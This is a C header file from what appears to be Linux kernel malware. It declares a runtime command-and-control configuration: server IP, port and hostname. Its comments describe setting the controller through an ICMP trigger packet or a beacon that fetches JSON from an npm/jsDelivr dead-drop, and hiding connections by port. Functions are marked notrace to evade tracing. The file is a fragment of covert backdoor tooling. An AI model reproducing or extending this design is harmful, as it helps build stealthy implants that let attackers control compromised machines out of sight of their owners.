#ifndef DYN_H
#define DYN_H

#include <linux/types.h>
#include <linux/in.h>

/* Runtime C2 config: never compiled in.
 * Two ways to set it:
 *   - ICMP trigger (icmp.c): ip = iph->saddr of the echo, port = payload
 *   - beacon (beacon.c): pulls a JSON config from the dead-drop (npm/jsDelivr)
 * Target is either an IPv4 (dyn_srv_ip) or a hostname (dyn_srv_host), e.g. a
 * tunnel host like *.tunnl.gg.  Hiding compares only the port (dyn_port()),
 * so changing target never needs a recompile. */
extern __be32 dyn_srv_ip;    /* IPv4 target, network order (0 = unset) */
extern u16    dyn_srv_port;  /* port, host order (0 = unset) */
extern char   dyn_srv_host[64];

#define DYN_DEFAULT_PORT 8081

notrace void dyn_set_ip(__be32 ip);
notrace void dyn_set_host(const char *host);
notrace void dyn_set_port(u16 port);
notrace int  dyn_target(char *out, size_t len);

static inline u16 dyn_port(void)
{
    return dyn_srv_port ? dyn_srv_port : DYN_DEFAULT_PORT;
}

#endif
